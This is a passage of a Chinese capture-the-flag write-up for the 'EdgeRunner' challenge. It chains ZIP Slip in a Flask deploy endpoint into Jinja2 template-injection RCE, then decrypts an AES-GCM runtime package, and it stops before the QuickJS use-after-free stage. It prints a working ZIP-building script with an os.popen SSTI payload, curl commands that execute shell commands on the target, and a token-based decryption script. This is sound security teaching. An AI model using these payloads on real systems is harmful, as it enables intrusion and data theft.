---
title: "长城杯网数智安全大赛2026 - EdgeRunner"
description: "ZIP Slip 覆盖模板触发 SSTI RCE，解密 AES-GCM 包还原 QuickJS，typed-array UAF 越界任意读解出 flag。"
date: 2026-12-27
author: "AlbusPhos"
category: "Pwn"
subcategory: "Web-to-Pwn & QuickJS UAF"
tags: ["pwn", "web", "zip-slip", "jinja2-ssti", "quickjs", "uaf", "arraybuffer", "arbitrary-read", "aes-256-gcm", "hkdf", "cve-2026-41337"]
difficulty: "Hard"
my_difficulty: "Insane"
event: "长城杯网数智安全大赛2026"
points: 936.8
first_blood: false
cve: ["CVE-2026-41337"]
vuln_type: ["zip-slip", "server-side-template-injection", "use-after-free", "out-of-bounds-read"]
technique: ["zip-slip-template-overwrite", "jinja2-ssti-rce", "hkdf-hmac-aes-gcm-package-protocol", "quickjs-reverse-engineering", "small-block-allocator-grooming", "arraybuffer-pointer-hijack", "arbitrary-read", "custom-cbc-decryption"]
---

## Meta Info

### Challenge Statement

> 平台仅提供题目名 `EdgeRunner` 与 Web 控制台地址，未下发独立文本题面；以下题面根据初始侦察与后续源码阅读概括。

EdgeRunner 是一个边缘函数部署平台控制台：用户可以在 `/functions/new` 上传 ZIP 部署 JavaScript 函数，在 `/releases` 查看节点保留的历史函数包。控制台显示 `Node Agent: edgerunner-node 2.1.0`、`Security Status: Patched`，但容器内实际运行着带漏洞的 QuickJS 运行时；该运行时由 xinetd 在 `127.0.0.1:5001` 启动，启动时以 root 预加载 `/app/flag` 后降权到 `ctf`。目标是通过 Web 接口与节点运行时读取并解密 flag。


### Attachments

原始附件目录未随题解保留，附件需通过题目远程接口获取。下表只列出源 WP 中可验证的远程产物，不编造原始附件哈希/大小：

| Filename | Size | Type | SHA256 | Notes |
| --- | --- | --- | --- | --- |
| `edgerunner.bin` | 3,513,384 B | ELF 64-bit LSB executable, x86-64, statically linked, stripped | `aa9405dac5c79a7c4efb4e011a5ff135ece390c409d79b854819d44fd970b763` | 非原始附件；由远程加密包传输协议（27 chunks）还原的节点运行时 `/app/cache/edgerunner` |

### Remote / Target

- Web：`http://web-5a2e970da6.ccb.xctf.org.cn/`（外部 80 → 容器 Nginx `9999` → Flask `127.0.0.1:5000`）
- QuickJS xinetd：`127.0.0.1:5001`（`server=/app/cache/edgerunner`，root 预加载 `/app/flag` 后降权到 uid/gid 1000 `ctf`）
- 内部执行 API：`POST /api/v1/internal/execute-js`（需 `X-Internal-Token`，最大 32768 字节，超时 15s）
- 加密包协议：`/api/v1/packages/edgerunner`（challenge / session / chunk，`AES-256-GCM` + `HKDF-SHA256`，27 chunks）
- 关键目标文件：`/app/web/config.py`、`/app/web/pkgproto.py`、`/app/web/gen_chunks.py`、`/app/cache/.chunks/edgerunner/`、`/tmp/update.log`、`/app/config/internal_token`、`/app/flag`

### Environment

| Tool/Component | Version |
| --- | --- |
| OS | Kali GNU/Linux Rolling x86_64 |
| Python | 3.14.11 |
| Python cryptography | 48.0.1 |
| GDB | 17.1 |
| curl | 8.24.0-rc2 |
| file | 5.47 |

### Flag

```text
flag{MVfdexUwWjw9PllxnmTJpXUjCTWgyLPR}
```

提交回执（`2026-12-27T05:10:34.347+00:00`）：

```json
{"code":"AD-000000","message":"","detail":"","timestamp":1798319434.277383,"data":{"is_pass":true,"score":779.92,"is_duplicate":false}}
```

- Checkpoint ID：`060267e801e6adef7b4e4911e051c25e`
- Request ID：`17983482347433778644`

---

## Summary

目标是一个 Flask 边缘函数部署平台 + 本地 QuickJS 运行时：`POST /api/v1/functions/deploy` 解压 ZIP 时未校验 entry 路径，可通过 ZIP Slip 覆盖 `/app/web/templates/404.html`，在 `TEMPLATES_AUTO_RELOAD=True` 下立即触发 Jinja2 SSTI RCE。拿到 `www-data` 权限后读取 `/app/web/config.py` 得到 `INTERNAL_API_TOKEN`，一方面调用 `POST /api/v1/internal/execute-js` 进入以 `ctf` 运行的 QuickJS，另一方面按 HKDF/HMAC/AES-256-GCM 包协议解密 27 个 chunk 还原 `edgerunner` 二进制。`/tmp/update.log` 显示“Patched”只是界面状态，节点因 registry manifest 丢失与 pin 配置被回滚到 `quickjs-2026-06-04`，存在 CVE-2026-41337：固定长度 ArrayBuffer 执行 `transfer(0)` 后，`Uint8Array` 视图仍保留旧的 `ptr` 与 `count=1`，且 `typed_array_is_oob` 的 detached 判断被绕过。利用 64 字节小对象大小类把 1 字节 UAF 升级为 255 字节 OOB，再篡改相邻 `JSArrayBuffer` 的 `data` 指针指向 non-PIE 固定 BSS `0x758880`，读出预加载的 flag 长度与密文；最后用从二进制常量还原的自定义 CBC 密码解密得到 flag。

<details>
<summary>Attack Chain Diagram</summary>

```mermaid
graph TD
    A["POST /api/v1/functions/deploy ZIP Slip"] --> B["覆盖 /app/web/templates/404.html"]
    B --> C["Jinja2 SSTI -> www-data RCE"]
    C --> D["读取 config.py / pkgproto.py / /tmp/update.log"]
    D --> E["HMAC 认证 + HKDF -> 27 个 AES-256-GCM chunk -> edgerunner.bin"]
    E --> F["逆向 preload 自定义 CBC -> flag 密文固定于 BSS 0x758880/0x758888"]
    F --> G["CVE-2026-41337: detach 后 Uint8Array 保留 ptr 与 count=1"]
    G --> H["1 字节 UAF -> 覆写相邻 ArrayBuffer.byte_length=255 -> 255B 越界窗口"]
    H --> I["篡改 rw.data=0x758880 -> 读取 64 字节预加载密文"]
    I --> J["泄露 L=48 + 密文 -> flagcrypto.py 解密 flag"]
```

</details>

---

## Initial Recon

### Observed Information

控制台提供五个主要页面：

- `/`：Dashboard
  - `Deployed Functions` 初始为空，`Total Executions: 1,247`，`Memory Usage: 45MB`，`Uptime: 72h`
  - `Node Agent: edgerunner-node 2.1.0`
  - `Artifact Repository: registry.internal/edge-nodes`
  - `Last Sync: 2026-10-19 · 0 packages changed`
  - `Security Status: Patched`
- `/functions`：函数列表，初始为空
- `/functions/new`：上传 ZIP 部署函数
- `/releases`：节点保留的历史函数包
- `/settings`：平台配置（Bundle size limit 2 MB；Execution timeout 15 s；Update channel stable）

`/api/v1/releases` 返回的历史包：

| function | version | package | status |
|---|---|---|---|
| hello-world | 1.0.0 | `hello-world-1.0.0.zip` | active |
| auth-middleware | 2.3.1 | `auth-middleware-2.3.1.zip` | active |
| image-resizer | 1.4.2 | `image-resizer-1.4.2.zip` | previous |
| image-resizer | 1.5.0 | `image-resizer-1.5.0.zip` | active |
| webhook-relay | 0.9.0 | `webhook-relay-0.9.0.zip` | active |

`image-resizer` 的 1.4.2/1.5.0 差异看上去很像漏洞点：1.4.2 使用 `format: q.fmt || "webp"` 没有格式校验，1.5.0 增加了 `["webp", "avif", "jpeg"].includes(q.fmt) ? q.fmt : "webp"` 白名单；但前端 `app.js` 只支持列出、部署、删除函数，部署表单的 `deployFunction()` 也只发送 `name` 和 `package`，不发送 trigger；猜测 `/api/hello`、`/api/auth`、`/api/data`、`/api/webhook`、`/api/resize`、`/api/probe` 等均返回 404；`releases` 页面没有 rollback 按钮，后端也没有 rollback API。`functions` 初始为空，部署接口只负责解压到目录，不负责注册 HTTP 路由。

初始 API 列表：

| 方法与路径 | 说明 |
|---|---|
| `GET /api/v1/health` | 健康检查，免限流 |
| `GET /api/v1/stats` | 节点统计 |
| `GET /api/v1/functions` | 扫描 `/app/web/functions` 列出目录 |
| `POST /api/v1/functions/deploy` | 上传 ZIP 并解压部署 |
| `DELETE /api/v1/functions/<name>/delete` | 删除函数目录 |
| `GET /api/v1/releases` | 返回 `releases.json` 和包大小 |
| `GET /api/v1/packages/<filename>` | 下载历史函数包；`edgerunner` 走加密传输协议 |
| `POST /api/v1/internal/execute-js` | 内部执行 JS 接口（需要 `X-Internal-Token`） |
| `GET /api/v1/packages/edgerunner/challenge` | 获取一次性 challenge nonce |
| `POST /api/v1/packages/edgerunner/session` | 提交 HMAC proof，换取 session |
| `GET /api/v1/packages/edgerunner/chunk/<seq>` | 使用 `X-Session` 下载密文分块 |

后续通过 RCE 读到的进程、配置与 Nginx 配置表明部署结构如下：

- 反向代理：Nginx，master 以 root 运行，worker 降权为 `edgeweb`；监听 `9999`，代理到 Flask `127.0.0.1:5000`；外部平台把 80 端口映射到容器内 9999。
- Web Tier：Flask（Werkzeug），由 `setpriv --reuid=www-data --regid=www-data --clear-groups` 启动；代码目录 `/app/web`；可写目录包括 `/app/web/functions`、`/app/web/uploads`、`/app/web/templates`；`/app/web/static` 和 `/app/web` 本身为 root 所有，`www-data` 不可写。
- 节点运行时：`/app/cache/edgerunner`，权限 `750 root:edgecache`，由 xinetd 在 `127.0.0.1:5001` 启动；二进制启动时以 root 预加载 `/app/flag`，之后永久降到 uid/gid 1000（`ctf`）；`/app/flag` 权限为 `0400 root:root`，大小 39 字节。

限流机制（很重要）：

| bucket | 请求数 / 窗口 |
|---|---|
| `page` | 120 / 60s |
| `api` | 30 / 60s |
| `deploy` | 10 / 60s |
| `download` | 40 / 60s |
| `internal` | 10 / 60s |

- 违规后返回 429：`{"error":"rate limited","retry_after":N,"strikes":K}`。
- 退避：`base=5s`，按 `strikes` 指数退避，最大 300s，`RATE_DECAY_SECONDS=600`。
- Flask 的 `_client_ip()` 取 `X-Real-IP` 或 `remote_addr`，但 Nginx 代理时执行 `proxy_set_header X-Real-IP $remote_addr;`，因此伪造 `X-Forwarded-For` / `X-Real-IP` 不能绕过限流，Nginx 和 Flask 各自还有一层限流。
- 侦察阶段高速扫描接口很容易触发 429 并进入较长锁定；实际利用只需要少量高价值请求。

### Decision Reasoning

基于以上信息的方向判断：

- 页面和 `app.js` 都没有函数调用入口，`image-resizer` 版本差异与 releases 更像剧情烟雾弹 → 先把注意力放到唯一可写入服务端文件系统的 `POST /api/v1/functions/deploy`。
- 部署接口接收 ZIP 并解压到函数目录 → 重点测试 ZIP entry 的路径穿越；若拿到任意文件写，模板文件是低成本 RCE 落点，因为 Flask 模板在错误页会动态渲染。
- 控制台显示 `Patched`、`Last Sync` 为 `2026-10-19`，但存在 `/api/v1/packages/edgerunner` 受保护加密包和需 token 的 `/api/v1/internal/execute-js` → 节点运行时很可能是真正的 PWN 目标；拿到 Web RCE 后应优先读取 `/app/web/config.py` 与 `/tmp/update.log`。
- 目标限流严格且实例多人共享 → 不进行无目标 fuzz，先通过部署接口最小化验证路径穿越，再用单条命令逐次读取源码与线索。

---

## Workflow

### Step 1: ZIP Slip 覆盖 404 模板 → Jinja2 SSTI RCE

#### 有漏洞的部署代码

通过 RCE 后从 `/app/web/app.py` 读到的部署逻辑：

```python
@app.route('/api/v1/functions/deploy', methods=['POST'])
def deploy_function():
    """Deploy a function bundle (zip). The bundle is extracted into
    functions/<name>/ and the files are served by the runtime."""
    if 'package' not in request.files:
        return jsonify({'error': 'No package file provided'}), 400

    package = request.files['package']
    if not package.filename:
        return jsonify({'error': 'Empty filename'}), 400

    func_name = secure_filename(request.form.get('name', '')) or \
        secure_filename(package.filename).replace('.zip', '')
    if not func_name:
        return jsonify({'error': 'Invalid function name'}), 400

    zip_path = os.path.join(UPLOAD_DIR, secure_filename(package.filename))
    package.save(zip_path)

    deploy_dir = os.path.join(FUNCTIONS_DIR, func_name)
    os.makedirs(deploy_dir, exist_ok=True)

    try:
        with zipfile.ZipFile(zip_path, 'r') as zf:
            file_list = zf.namelist()
            for member in file_list:
                member_path = os.path.join(deploy_dir, member)
                if member.endswith('/'):
                    os.makedirs(member_path, exist_ok=True)
                    continue
                parent = os.path.dirname(member_path)
                if parent:
                    os.makedirs(parent, exist_ok=True)
                with zf.open(member) as source, open(member_path, 'wb') as target:
                    shutil.copyfileobj(source, target)
    except zipfile.BadZipFile:
        return jsonify({'error': 'Invalid zip file'}), 400
    except OSError as e:
        return jsonify({'error': 'Extraction failed: %s' % e}), 500

    return jsonify({
        'status': 'deployed',
        'name': func_name,
        'path': deploy_dir,
        'files': file_list,
    })
```

问题点：

1. `secure_filename` 只处理函数名和上传 ZIP 的文件名，不检查 ZIP 内部 entry 名；
2. 没有 `os.path.realpath()` / `commonpath()` 校验；
3. 使用自定义循环 `os.path.join(deploy_dir, member)` 直接写入，未经过标准库 `extractall()` 的路径清理，ZIP 内的 `../../` 可穿越出部署目录；
4. 部署函数目录是 `/app/web/functions/<name>`，因此 `../../templates/404.html` 正好到 `/app/web/templates/404.html`。

#### 为什么目标是 `templates/404.html`

`app.py` 开头有一句非常明显的注释：

```python
# Function bundles may update their own error pages; keep templates hot-reloaded
# so a redeploy shows up without restarting the web tier.
app.config['TEMPLATES_AUTO_RELOAD'] = True
```

- `/app/web/templates` 目录 owner 是 `www-data`，可写；
- 404 处理函数：

```python
@app.errorhandler(404)
def not_found(e):
    return render_template('404.html'), 404
```

- `TEMPLATES_AUTO_RELOAD=True`，覆盖 `404.html` 后立刻生效，不需要重启 Flask。

补充验证：

- 试图写 `../../static/xxx` 返回：

```json
{"error":"Extraction failed: [Errno 13] Permission denied: '/app/web/functions/zslip/../../static/zipslip-probe.txt'"}
```

  证明路径穿越确实发生，同时 `/app/web/static` 不可写；
- 写 `../../er-probe-web.txt` 也报 Permission denied，说明 `/app/web` 本身不可写；
- 写 `../../templates/404.html` 成功，说明 `/app/web/templates` 可写且是合适的落点。

#### 构造覆盖 404 模板的 ZIP

模板内容由一个 Jinja2 表达式输出标签完成：`config.__class__.__init__.__globals__.os.popen(c).read()`。Flask 的 Jinja2 环境默认注入 `config`，`config.__class__.__init__.__globals__['os']` 可拿到 `os` 模块，`request.args.get('c')` 从 URL 读取命令。下面用字符串拼接构造表达式标签，展开后即标准 Jinja2 SSTI 模板：

```python
import zipfile, json

payload = (
    "<!doctype html><html><body><pre>"
    "{% set c = request.args.get('c', '') %}"
    "{% if c %}"
    "{" + "{ config.__class__.__init__.__globals__.os.popen(c).read() }" + "}"
    "{% else %}404{% endif %}</pre></body></html>"
)

with zipfile.ZipFile('r0_tpl.zip', 'w') as z:
    z.writestr('package.json', json.dumps({
        "name": "r0_coord_tpl",
        "version": "1.0.0",
        "runtime": "javascript",
        "entrypoint": "index.js"
    }))
    z.writestr('index.js', 'export default async function handler(request){return {status:200, body:"ok"}}')
    z.writestr('../../templates/404.html', payload)
```

上传部署：

```bash
curl -sS -F 'name=r0_coord_tpl' \
  -F 'package=@r0_tpl.zip;type=application/zip' \
  http://web-5a2e970da6.ccb.xctf.org.cn/api/v1/functions/deploy
```

返回：

```json
{"files":["package.json","index.js","../../templates/404.html"],"name":"r0_coord_tpl","path":"/app/web/functions/r0_coord_tpl","status":"deployed"}
```

返回的 `files` 数组直接带出了穿越路径 `../../templates/404.html`，说明没有做任何清理。

#### 触发 SSTI RCE

请求任意不存在路径：

```bash
curl -sS 'http://web-5a2e970da6.ccb.xctf.org.cn/coord-nonexistent?c=id'
```

响应（HTTP 404，但 body 已经被模板替换）：

```html
<!doctype html><html><body><pre>uid=33(www-data) gid=33(www-data) groups=33(www-data)
</pre></body></html>
```

之后每次执行单条命令即可，例如：

```bash
curl -sS -G --data-urlencode 'c=cat /app/web/config.py' \
  http://web-5a2e970da6.ccb.xctf.org.cn/coord-nonexistent
```

> 实战小坑：尝试在 `?c=` 中塞入分号串联多条命令（`id; echo ---; ls ...`）时，外层网关直接返回空响应（curl exit 52）。拆成一次请求一条命令就能稳定执行。

---

### Step 2: 读取配置、包协议源码与 `/tmp/update.log`

通过 RCE 列目录：

```text
/app/web:
__pycache__
app.py
config.py
functions
gen_chunks.py
pkgproto.py
releases.json
static
templates
uploads
```

`/app/web/config.py` 关键内容：

```python
PLATFORM_VERSION = '2.1.0'
QUICKJS_VERSION = '2026-06-04'

# QuickJS runtime service (xinetd, 127.0.0.1:5001, runs as user ctf)
QUICKJS_HOST = '127.0.0.1'
QUICKJS_PORT = 5001
QUICKJS_TIMEOUT = 15

# Shared secret between the web tier and the internal execution API.
# (the runtime side keeps a copy in /app/config/internal_token)
INTERNAL_API_TOKEN = 'edgerunner_internal_a7b3c9d2e8f1'

# Package transfer protocol (agent cache streaming)
PACKAGE_CHUNK_SIZE = 131072
PACKAGE_KEY_INFO = b'edgerunner-package-v1'
PUBLIC_PACKAGE_SECRET = b'edge-node-public-package-secret-v1'
PACKAGE_SESSION_TTL = 300
PACKAGE_CHALLENGE_TTL = 60

RATE_LIMITS = {
    'page': (120, 60),
    'api': (30, 60),
    'deploy': (10, 60),
    'download': (40, 60),
    'internal': (10, 60),
}
RATE_BASE_DELAY = 5
RATE_MAX_DELAY = 300
RATE_DECAY_SECONDS = 600
```

`/app/web/pkgproto.py` 关键函数：

```python
def package_nonce(name):
    """Deterministic 128-bit per-package nonce (also the HKDF salt)."""
    return hashlib.sha256(b'edgerunner-pkg-nonce-v1|' + name.encode()).digest()[:16]

def hkdf_sha256(ikm, salt, info, length=32):
    prk = hmac.new(salt, ikm, hashlib.sha256).digest()
    okm = b''
    t = b''
    counter = 1
    while len(okm) < length:
        t = hmac.new(prk, t + info + bytes([counter]), hashlib.sha256).digest()
        okm += t
        counter += 1
    return okm[:length]

def content_key(name):
    secret = INTERNAL_API_TOKEN.encode() if name == 'edgerunner' else PUBLIC_PACKAGE_SECRET
    info = PACKAGE_KEY_INFO + b'|' + name.encode()
    return hkdf_sha256(secret, package_nonce(name), info, 32)

def chunk_nonce(name, seq):
    return package_nonce(name)[:8] + seq.to_bytes(4, 'big')

def chunk_aad(name, seq, plain_len):
    return (name.encode() + b'|' + package_nonce(name) +
            seq.to_bytes(4, 'big') + plain_len.to_bytes(4, 'big'))
```

`/app/web/gen_chunks.py` 中的注释也很关键：

```python
"""Build-time chunker: split packages and encrypt them with AES-256-GCM.

Layout: /app/cache/.chunks/<package>/<seq>.bin and manifest.json.
The plaintext runtime binary itself stays 750 root:edgecache; only these
ciphertext chunks (644) are readable by the web tier.
"""
```

也就是说，`/app/cache/edgerunner` 本身是 root:edgecache 的 750 权限，但 `.chunks` 下的密文分块是 644，Web Tier / `www-data` 可以读；而解密密钥可以由 Web Tier 配置中的 token 推导。

通过 `www-data` RCE 列举 `/tmp` 时发现世界可读文件 `/tmp/update.log`，其中关键内容：

```text
# /tmp/update.log - edgerunner-node agent (edge-node-07)
# Managed by the platform; do not edit manually.
...
2026-09-12T03:14:11Z INFO  [agent] installing runtime package quickjs-2026-06-04 (linux/amd64, static)
2026-09-12T03:14:14Z INFO  [agent] runtime installed: /app/cache/edgerunner <- quickjs-2026-06-04 (local package cache: /app/cache)
2026-09-12T03:14:14Z INFO  [agent] internal execution API enabled: POST /api/v1/internal/execute-js (X-Internal-Token, secret in /app/config/internal_token, mirrored in /app/web/config.py)
2026-09-12T03:14:15Z INFO  [agent] xinetd service edgerunner listening on 127.0.0.1:5001 (user ctf), runtime preloads /app/flag at startup
...
2026-10-03T02:00:03Z ALERT [advisor] CVE-2026-41337 (high) quickjs < 2026-06-04-patched: typed array use-after-free after ArrayBuffer detach (typed_array_is_oob bypass), arbitrary read/write inside the runtime process
2026-10-03T02:00:03Z INFO  [agent] applying patch package quickjs-2026-06-04-patched
2026-10-03T02:00:07Z PATCH [agent] runtime replaced: /app/cache/edgerunner <- quickjs-2026-06-04-patched, service restarted
2026-10-03T02:00:07Z INFO  [agent] active QuickJS version: quickjs-2026-06-04-patched
...
2026-10-05T02:00:00Z WARN  [agent] artifact repository sync failed: manifest for quickjs-2026-06-04-patched not found (registry.internal/edge-nodes: manifest unknown)
2026-10-05T02:00:01Z WARN  [agent] local version index inconsistent: current=quickjs-2026-06-04-patched, index=quickjs-2026-06-04 (stale index from 2026-09-12, operator override pin_runtime_version=quickjs-2026-06-04 in agent.conf)
2026-10-05T02:00:02Z INFO  [agent] enforcing pinned runtime version quickjs-2026-06-04 from local package cache /app/cache
2026-10-05T02:00:05Z ROLLBACK [agent] runtime replaced: /app/cache/edgerunner <- quickjs-2026-06-04 (rollback from quickjs-2026-06-04-patched), service restarted
2026-10-05T02:00:05Z INFO  [agent] active QuickJS version: quickjs-2026-06-04 (rolled back)
2026-10-05T02:00:05Z WARN  [agent] CVE-2026-41337 is NOT patched on this node: running quickjs-2026-06-04 (< quickjs-2026-06-04-patched). Runtime executes as user ctf and preloads /app/flag at startup.
```

这段日志把剧情串了起来：

- 公告说节点安全问题已经修复，控制台 `Security Status: Patched` 只是静态 UI / 最后一次检查结果；
- 实际上 `quickjs-2026-06-04-patched` 因 registry manifest 丢失、`pin_runtime_version=quickjs-2026-06-04` 被本地版本索引强制回滚；
- 当前运行的 QuickJS 仍存在 CVE-2026-41337：typed array use-after-free after ArrayBuffer detach、`typed_array_is_oob` bypass、arbitrary read/write inside the runtime process；
- 运行时以 `ctf` 运行，并在启动时预加载 `/app/flag`。

同时可以确定为什么不能直接通过 Web Tier 读 flag：`/app/flag` 是 `0400 root:root`，Web Tier 是 `www-data`；`/app/config` 是 `700 ctf:ctf`，Web 用户也不可读；只能通过节点运行时在降权前把 flag 预加载进内存，再利用内存破坏漏洞读出来。

> 该 CVE 编号来自目标环境 `/tmp/update.log` 的记录，且后续与上游 QuickJS 对比确认目标二进制的 typed-array 生命周期函数存在对应改动；这是题目环境内设定的漏洞（`cve` 字段保留该编号并在此说明来源）。

---

### Step 3: 内部 `execute-js` 与加密包传输协议

#### `execute-js` 内部接口

`app.py` 中：

```python
def run_quickjs(code):
    """Send JavaScript to the node runtime (xinetd service, user ctf) and
    return everything it prints before the connection is closed."""
    with socket.create_connection((QUICKJS_HOST, QUICKJS_PORT), timeout=QUICKJS_TIMEOUT) as s:
        s.sendall(code.encode('utf-8', 'surrogateescape'))
        s.shutdown(socket.SHUT_WR)
        out = []
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            out.append(chunk)
    return b''.join(out).decode('utf-8', 'replace')

@app.route('/api/v1/internal/execute-js', methods=['POST'])
def internal_execute_js():
    token = request.headers.get('X-Internal-Token', '')
    if token != INTERNAL_API_TOKEN:
        return jsonify({'error': 'Unauthorized'}), 401
    data = request.get_json(silent=True)
    if not data or 'code' not in data:
        return jsonify({'error': 'Missing code field'}), 400
    code = data['code']
    if not isinstance(code, str) or len(code) > 32768:
        return jsonify({'error': 'Invalid code (max 32KB)'}), 400
    try:
        output = run_quickjs(code)
    except socket.timeout:
        return jsonify({'error': 'Execution timeout'}), 408
    except OSError as e:
        return jsonify({'error': 'Runtime unavailable: %s' % e}), 503
    return jsonify({'status': 'success', 'output': output})
```

请求格式：

```http
POST /api/v1/internal/execute-js
Content-Type: application/json
X-Internal-Token: edgerunner_internal_a7b3c9d2e8f1

{"code":"print('hello')"}
```

返回值就是 QuickJS 进程 stdout 的全部内容。xinetd 配置：

```text
service edgerunner
{
    disable         = no
    socket_type     = stream
    protocol        = tcp
    wait            = no
    # qjs starts as root only to preload /app/flag, then permanently drops
    # to uid/gid 1000 (ctf) before parsing any JavaScript.
    user            = root
    groups          = no
    type            = UNLISTED
    port            = 5001
    bind            = 127.0.0.1
    server          = /app/cache/edgerunner
    per_source      = 50
    rlimit_cpu      = 10
    rlimit_as       = 512M
    flags           = NODELAY
}
```

#### `edgerunner` 包传输协议

`/api/v1/packages/edgerunner` 不像公共函数 zip 那样直接返回文件，而是：

1. `GET /api/v1/packages/edgerunner` → 428，返回 manifest 信息：

```json
{
  "error": "transfer session required",
  "package": "edgerunner",
  "size": 3513384,
  "chunk_size": 131072,
  "chunks": 27,
  "auth": "hmac-sha256",
  "algo": "AES-256-GCM",
  "kdf": "HKDF-SHA256"
}
```

2. `GET /api/v1/packages/edgerunner/challenge` → 返回一次性 nonce，TTL 60 秒：

```json
{"auth":"hmac-sha256","nonce":"...","proof":"hmac-sha256(token, nonce)","ttl":60}
```

3. 计算：

```python
proof = hmac.new(INTERNAL_API_TOKEN.encode(), nonce.encode(), hashlib.sha256).hexdigest()
```

4. `POST /api/v1/packages/edgerunner/session`，JSON body：

```json
{"nonce":"...","proof":"..."}
```

   返回：

```json
{
  "sid":"...",
  "package":"edgerunner",
  "chunk_size":131072,
  "chunks":27,
  "expires":300,
  "package_nonce":"031396f601ba4e245441f286b24e157f",
  "algo":"AES-256-GCM",
  "kdf":"HKDF-SHA256",
  "kdf_info":"edgerunner-package-v1|edgerunner",
  "key":null
}
```

5. 逐块请求 `GET /api/v1/packages/edgerunner/chunk/<seq>`，Header 带 `X-Session: <sid>`。响应 Header 给出 `X-Chunk-Seq`、`X-Chunk-Len`（明文长度）、`X-Chunk-Nonce`（12 字节 GCM nonce）、`X-Chunk-Aad`（GCM AAD）。
6. 本地用 token 派生 AES-256-GCM 密钥并解密：

```python
package_nonce = bytes.fromhex("031396f601ba4e245441f286b24e157f")
key_info = b"edgerunner-package-v1|edgerunner"
key = hkdf_sha256(INTERNAL_API_TOKEN.encode(), package_nonce, key_info, 32)
AESGCM(key).decrypt(chunk_nonce, ciphertext, aad)
```

实际下载结果：

- 27 个 chunk；
- 前 26 块密文各 131088 字节，明文各 131072 字节；
- 最后一块密文 105528 字节，明文 105512 字节；
- 总明文大小：`3,513,384` 字节；
- 解密后文件 SHA-256：`aa9405dac5c79a7c4efb4e011a5ff135ece390c409d79b854819d44fd970b763`。

完整下载/解密脚本 `get_edgerunner.py`：

```python
#!/usr/bin/env python3
import urllib.request, urllib.error, json, time, os, hmac, hashlib, sys
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

BASE = 'http://web-5a2e970da6.ccb.xctf.org.cn'
TOKEN = 'edgerunner_internal_a7b3c9d2e8f1'
OUT = 'edgerunner_pkg'
os.makedirs(OUT, exist_ok=True)


def rq(path, method='GET', headers=None, data=None):
    h = {'User-Agent': 'Mozilla/5.0'}
    h.update(headers or {})
    req = urllib.request.Request(BASE + path, method=method, headers=h, data=data)
    for attempt in range(8):
        try:
            with urllib.request.urlopen(req, timeout=20) as r:
                return r.status, dict(r.headers), r.read()
        except urllib.error.HTTPError as e:
            body = e.read()
            if e.code == 429:
                ra = int(e.headers.get('Retry-After') or 5)
                print(f'429 on {path}, sleeping {ra + 1}s: {body[:160]}', flush=True)
                time.sleep(ra + 1)
                continue
            return e.code, dict(e.headers), body
        except Exception as e:
            print('ERR', path, e, flush=True)
            time.sleep(2)
    raise RuntimeError('too many retries ' + path)


st, h, b = rq('/api/v1/packages/edgerunner/challenge')
print('challenge', st, b[:300], flush=True)
nonce = json.loads(b)['nonce']
proof = hmac.new(TOKEN.encode(), nonce.encode(), hashlib.sha256).hexdigest()
payload = json.dumps({'nonce': nonce, 'proof': proof}).encode()

st, h, b = rq('/api/v1/packages/edgerunner/session', 'POST',
              {'Content-Type': 'application/json'}, payload)
print('session', st, b[:500], flush=True)
if st != 200:
    sys.exit(1)

sess = json.loads(b)
sid = sess['sid']
chunks = sess['chunks']
pkg_nonce = bytes.fromhex(sess['package_nonce'])
key_info = sess['kdf_info'].encode()
print('sid', sid, 'chunks', chunks, 'pkg_nonce', pkg_nonce.hex(),
      'key_info', key_info, flush=True)


def hkdf(ikm, salt, info, length=32):
    prk = hmac.new(salt, ikm, hashlib.sha256).digest()
    okm = b''
    t = b''
    c = 1
    while len(okm) < length:
        t = hmac.new(prk, t + info + bytes([c]), hashlib.sha256).digest()
        okm += t
        c += 1
    return okm[:length]


key = hkdf(TOKEN.encode(), pkg_nonce, key_info, 32)
aes = AESGCM(key)
plain_parts = []

for seq in range(chunks):
    st, h, b = rq(f'/api/v1/packages/edgerunner/chunk/{seq}',
                  headers={'X-Session': sid})
    if st != 200:
        print('chunk fail', seq, st, b[:200])
        sys.exit(2)
    open(f'{OUT}/{seq}.bin', 'wb').write(b)
    cn = bytes.fromhex(h['X-Chunk-Nonce'])
    aad = bytes.fromhex(h['X-Chunk-Aad'])
    plen = int(h['X-Chunk-Len'])
    pt = aes.decrypt(cn, b, aad)
    if len(pt) != plen:
        print('len mismatch', seq, len(pt), plen)
    plain_parts.append(pt)
    print(f'chunk {seq}: ct={len(b)} pt={len(pt)}', flush=True)
    time.sleep(0.03)

plain = b''.join(plain_parts)
open(f'{OUT}/edgerunner.bin', 'wb').write(plain)
print('TOTAL plaintext', len(plain), 'sha256', hashlib.sha256(plain).hexdigest())
```

---

### Step 4: `edgerunner.bin` 二进制逆向与预加载 flag 加密

#### 二进制基础信息

```text
$ file edgerunner.bin
ELF 64-bit LSB executable, x86-64, version 1 (GNU/Linux),
statically linked, BuildID[sha1]=46f74ed441136f7b537dc2b0fa0c50b961a3fb58,
for GNU/Linux 3.2.0, stripped

Size: 3,513,384 bytes
SHA-256: aa9405dac5c79a7c4efb4e011a5ff135ece390c409d79b854819d44fd970b763
```

保护属性：

```text
RELRO:    Partial RELRO
Canary:   No canary found
NX:       NX enabled
PIE:      No PIE
Symbols:  No Symbols
```

`.comment`：

```text
GCC: (Ubuntu 11.4.0-1ubuntu1~22.04.3) 11.4.0
```

关键特征：

- 这是基于 Bellard QuickJS 的 `qjs` 可执行文件，字符串中有 `QuickJS version 2026-06-04`；
- 但二进制实际包含 2026-06-04 发布之后的 master 特性：`DisposableStack`、`SuppressedError`、`AsyncDisposableStack`、`Iterator.zip`、`Atomics.waitAsync`、`Promise.allKeyed`、`Array.fromAsync`、`Error.prototype.stack` getter；
- 这些特性与 master commit `1febd3c32a91a246a452428b33020a4a5ebc2c21`（2026-11-28）一致；
- 2026-12-12 才修复的一批问题在二进制里仍然存在（例如 `Set` 迭代提前结束、冻结数组 length、ArrayIterator 重入、WeakMap 非对象 key 崩溃等），与 `edgerunner` 的 mtime `Dec 11 10:32` 相符；
- 与上游 `1febd3c` 相比，typed-array / ArrayBuffer 生命周期相关函数被植入了 CVE-2026-41337 缺陷（后文详细分析）。

#### 启动流程 / preload 逻辑

`main` 入口在 `0x401e30`，不是普通 qjs 的 main，而是包含一段自定义 preload 代码。流程如下：

